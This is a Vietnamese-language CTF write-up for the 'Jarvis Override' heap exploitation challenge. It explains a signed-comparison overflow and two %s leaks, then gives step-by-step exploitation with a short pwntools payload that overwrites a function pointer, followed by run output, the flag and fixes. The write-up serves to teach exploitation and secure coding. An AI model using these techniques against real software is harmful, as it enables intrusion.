---
title: "Jarvis Override"
ctf_event: "l3m0n"
category: "pwn"
difficulty: "hard"
points: 320
date: "2026-11-28"
operator: "r00tK1ngX"
flag: "L3m0n{0d0cb10ba863f3ff58c98aa39c835a20}"
tags: [pwn, heap, signed-comparison, pie-leak, partial-overwrite, decoy-flag]
---

# 🚩 [WRITEUP] Jarvis Override (PWN) — L3m0nCTF 2026

## 01. TỔNG QUAN TÁC CHIẾN (EXECUTIVE SUMMARY)
Binary `jarvis` (ELF64 PIE, stripped, Full RELRO, NX, seccomp chặn execve) mở một menu
quản lý "protocol / command / token". Lỗi cốt lõi: `Edit Command` so sánh độ dài payload
bằng **so sánh có dấu** (`if (len < 0x19)`) nên `len = -1` lọt qua và được truyền vào
`read()` dưới dạng `uint32` → `read(0, buf, 0xFFFFFFFF)` = heap overflow.
Ghép với hai điểm rò rỉ (`%s` của protocol để lấy PIE base, `%.32s` của command để lấy
integrity key), ta ghi đè con trỏ hàm của command trỏ tới hàm "override thật" và đọc
`/app/flag.txt`.

- **Mục tiêu**: đọc `/app/flag.txt` trên instance `h1.inst.l3m0nctf.xyz:30010`.
- **Lỗ hổng chính**: (1) signed/unsigned mismatch khi kiểm tra độ dài → heap overflow;
  (2) hai info-leak do dùng `%s` trên buffer không được bảo đảm kết thúc bằng NUL.

---

## 02. TRINH SÁT & MỔ XẺ MÃ NGUỒN (RECON & ROOT CAUSE ANALYSIS)
### A. Triage ban đầu
```bash
file ./src/jarvis
checksec --file=./src/jarvis
# ELF 64-bit LSB pie, stripped, 18568 B
# Full RELRO | No canary | NX | PIE | libseccomp
strings -a src/jarvis | grep -E 'L3m0n|/app|JARVIS'
# STARK-CORE 2.4.1 ... diag-key=L3m0n{a7c31f0e5b92d4486ff1c07a3e5d9b21}   <- decoy
# [JARVIS] Core authorisation: L3m0n{5d0b8e14c7a36f92014bd8e3fa7c6520}    <- decoy
# [JARVIS] Core override: %s ... /app/flag.txt                            <- thật
```

### B. Mổ xẻ điểm gãy

**(1) `Edit Command` — kiểm tra độ dài có dấu**
```c
/* FUN_00102349 */
if (local_10 < 0x19) {                                  /* int < 0x19 : SIGNED */
    FUN_0010231f(*(cmd_tbl + idx*8), local_10);          /* param_2 là uint  */
}
/* FUN_0010231f */
read(0, param_1, (ulong)param_2);                        /* (uint)-1 = 0xFFFFFFFF */
```
Gửi `-1` cho "Payload length" ⇒ `read` đọc tới 4 GiB vào chunk command 0x28 byte.
Trên socket, `read` trả về ngay khi có dữ liệu nên chỉ cần gửi đúng 40 byte là đủ ghi đè
tới `+0x27`.

**(2) `Show Protocol` — rò rỉ con trỏ code**
```c
/* FUN_00102485 */
printf("[PROTOCOL] active: %s\n", *(void **)(proto_tbl + idx*8));
```
Protocol layout: `name[0x10]` (do ta nhập), `version` (u64, `scanf("%lu")`), `fn ptr`.
Đặt `version = 0xFFFFFFFFFFFFFFFF` để `%s` không gặp byte 0 nào và chạy tiếp sang
`fn ptr` (`FUN_00101da0`) → in 6 byte đầu của con trỏ, dừng khi gặp 2 byte 0 cao.

**(3) `Show Command` — rò rỉ integrity key**
```c
/* FUN_00102547 */
printf("[COMMAND] queued: %.32s\n", *(void **)(cmd_tbl + idx*8));
```
Command layout: `data[0x18]`, `key[8]`, `fn ptr`. `%.32s` = 24 byte data + **đúng 8 byte key**.
Key sinh từ `/dev/urandom`, mọi byte `0x00` bị thay bằng `'*'` ⇒ không bao giờ cắt sớm.
Vì vậy chỉ cần data toàn ký tự in được (ví dụ `'A'*24`) là lấy được key nguyên vẹn.

**(4) Đường dẫn flag thật (hàm không có trong menu)**
```c
/* FUN_00101e3a — KHÔNG được gọi ở đâu trong menu */
if (*(long *)(param_1 + 0x10) == 0x9C4E17B3A5D2680F) {   /* movabs 0x9c4e17b3a5d2680f */
    fd = open("/app/flag.txt", 0);
    ...
    printf("[JARVIS] Core override: %s\n", buf);
}
```
Menu 9 "Override Core" lại gọi `FUN_00101f16` — hàm chỉ in một flag giả và `sleep(1)`.

---

## 03. TƯ DUY NGƯỜI RA ĐỀ (CHALLENGE AUTHOR MINDSET & INTENT)
- 🎯 **Ý đồ cốt lõi**: người chơi phải (a) nhận ra signed/unsigned bug, (b) tìm hai
  primitive leak *trong chính các hàm "show"* để vượt qua PIE + integrity check,
  (c) hiểu rằng `fn ptr` của command là điểm gọi hàm duy nhất điều khiển được
  (token có fn ptr nhưng không có đường gọi; protocol chỉ có hàm in).
- 🕳️ **Bẫy**:
  - Hai chuỗi `L3m0n{...}` nhét sẵn trong `.rodata` — một ở "diag-key", một ở output
    của menu 9. Cả hai đều là decoy; nộp là sai.
  - Menu token/revoke (double-free sẵn sàng) và `read` 0x10 byte ở protocol là mồi
    hướng người chơi sang tcache/UAF — trong khi lỗi thật nằm ở `Edit Command`.
  - `seccomp` chặn `execve/execveat` chỉ để loại bỏ hướng "shell" — flag đọc trực tiếp
    bằng `open/read/printf`, không cần ROP.
  - Anti-bruteforce PoW 21 bit + `alarm(240s)` giới hạn số lần thử.
- ⚡ **Intended vs Unintended**: đây là intended solve — lỗi signed comparison + leak
  qua `%s` đúng như thiết kế (magic constant và hàm `FUN_00101e3a` không thể tới bằng
  menu thường). Partial-overwrite 2 byte là *unintended nhưng không khả thi*:
  PIE base chỉ align 0x1000 nên byte thứ 2 của địa chỉ lẫn nibble của base.

---

## 04. QUY TRÌNH KHAI THÁC CHI TIẾT (STEP-BY-STEP)
1. **Bật instance**: `POST /api/v1/l3mon/instances {"challenge_id":114}` → `h1.inst.l3m0nctf.xyz:30010`
   (CSRF nonce lấy từ `<meta name="csrf-token">` của `/board/jarvis-override`).
2. **Vượt PoW**: brute `S` sao cho `sha256(token_hex || S)` có 21 bit 0 đầu (≈2^21 hash, 1–3 s).
3. **Leak PIE**: menu `1` (Register Protocol) với name = `'P'*16`, version = `18446744073709551615`;
   menu `6` (Show Protocol) index `0` → nhận 30 byte = name(16) + version(8) + 6 byte fn ptr
   `FUN_00101da0` → `base = leak - 0x1da0` (`base & 0xfff == 0` để tự kiểm tra).
4. **Leak key**: menu `2` (Issue Command) data = `'A'*24`; menu `7` (Show Command) index `0`
   → 32 byte, 8 byte cuối là integrity key.
5. **Ghi đè**: menu `5` (Edit Command) index `0`, payload length `-1`, rồi gửi 40 byte:
   `'C'*16 | p64(0x9C4E17B3A5D2680F) | key | p64(base + 0x1e3a)`.
6. **Kích hoạt**: menu `8` (Execute Command) index `0` → integrity check pass → `call fn ptr`
   → `FUN_00101e3a` thấy magic ở `+0x10` → in `/app/flag.txt`.

### 💻 PoC hoàn chỉnh
Xem `./exploit.py` trong thư mục này (chạy bằng `/usr/bin/python3 exploit.py <host> <port>`,
hoặc `local` để thử với `/app/flag.txt` giả):

```python
payload = (b"C"*16 + p64(0x9C4E17B3A5D2680F) + key + p64(base + 0x1E3A))
io.sendline(b"5"); io.sendline(b"0"); io.sendline(b"-1"); io.send(payload)
io.sendline(b"8"); io.sendline(b"0")
```

Bằng chứng chạy thật:
```text
[+] leak fn ptr   = 0x5597d724cda0
[+] PIE base      = 0x5597d724b000
[+] real override = 0x5597d724ce3a
[+] integrity key = d437de9a57fe9f75
[JARVIS] Core override: L3m0n{0d0cb10ba863f3ff58c98aa39c835a20}
```

---

## 05. CHIẾN LỢI PHẨM & CỜ ĐÃ CHIẾM ĐOẠT (FLAG CAPTURE)
```text
L3m0n{0d0cb10ba863f3ff58c98aa39c835a20}
```
Nộp qua `POST /api/v1/challenges/attempt` → `{"status":"correct","value":320}`;
`GET /api/v1/challenges/114` → `solved_by_me=true, attempts=1`.

---

## 06. KIẾN THỨC VÀ BÀI HỌC RÚT RA (KEY TAKEAWAYS & LESSONS LEARNED)
- 🧠 **Signed/unsigned mismatch là bug kinh điển**: `int len` kiểm tra `< 0x19` rồi
  truyền sang `read()` (size_t) → `-1` thành 4 GiB. Luôn kiểm tra kiểu của biến độ dài.
- 🧠 **`%s` trên struct là leak**: nếu field kế tiếp là con trỏ code và field trước đó
  ta kiểm soát được (không chứa NUL), `%s` sẽ nối sang con trỏ → lộ PIE/libc.
  `%lu` cho phép nhập `0xFFFFFFFFFFFFFFFF` để tránh NUL.
- 🧠 **Partial overwrite 2 byte chỉ đáng tin khi base align 0x10000**; PIE thường chỉ
  align 0x1000 → byte thứ 2 lẫn nibble base. Muốn partial overwrite thì phải biết
  nibble đó (hoặc overwrite đúng 1 byte).
- 🛠️ **Core dump + gdb** (`ulimit -c unlimited`, `si_addr == rip`) là cách nhanh nhất
  phân biệt "gọi sai địa chỉ" với "hàm chạy nhưng lỗi bên trong".
- ⚠️ **Thời gian lãng phí**: đoán partial overwrite 2 byte (1 vòng debug), và tin
  `/usr/bin/python3` vs `python3` là như nhau (venv của tool không có pwntools).
- ⚠️ Flag decoy trong `.rodata` và trong output của một menu là bẫy có chủ đích:
  luôn kiểm tra chéo với đường dẫn đọc flag thật (`/app/flag.txt`).

---

## 07. GÓC NHÌN PHÒNG THỦ (REMEDIATION & SECURE DESIGN)
- 🛡️ **Vá lỗi triệt để**:
  ```c
  long len;                              /* dùng kiểu không dấu, hoặc kiểm tra 2 đầu */
  if (len <= 0 || len > sizeof(cmd->data)) { reject(); }
  read(0, cmd->data, (size_t)len);       /* ép kiểu tường minh, bound theo sizeof */
  ```
- 🔒 **Defense-in-depth**:
  - Không dùng `%s` trên buffer nhị phân: dùng `%.*s` với độ dài tường minh hoặc
    `write(1, buf, len)`; luôn NUL-terminate trước khi in.
  - Không lưu con trỏ hàm trong object cùng cấp với dữ liệu người dùng; nếu buộc phải
    có, dùng bảng dispatch chỉ số (index → hàm cố định) thay vì con trỏ thô.
  - "Integrity key" copy vào từng object không có tác dụng chống ghi đè vì key nằm ngay
    sau buffer và bị rò rỉ qua `%.32s`; cần cơ chế khác (cookie trên stack, HMAC có
    secret không nằm trong vùng đọc được, hoặc tách metadata sang vùng riêng).
  - Bật `_FORTIFY_SOURCE`, canary, và kiểm tra `-Wsign-compare`/`-Wconversion` trong CI.
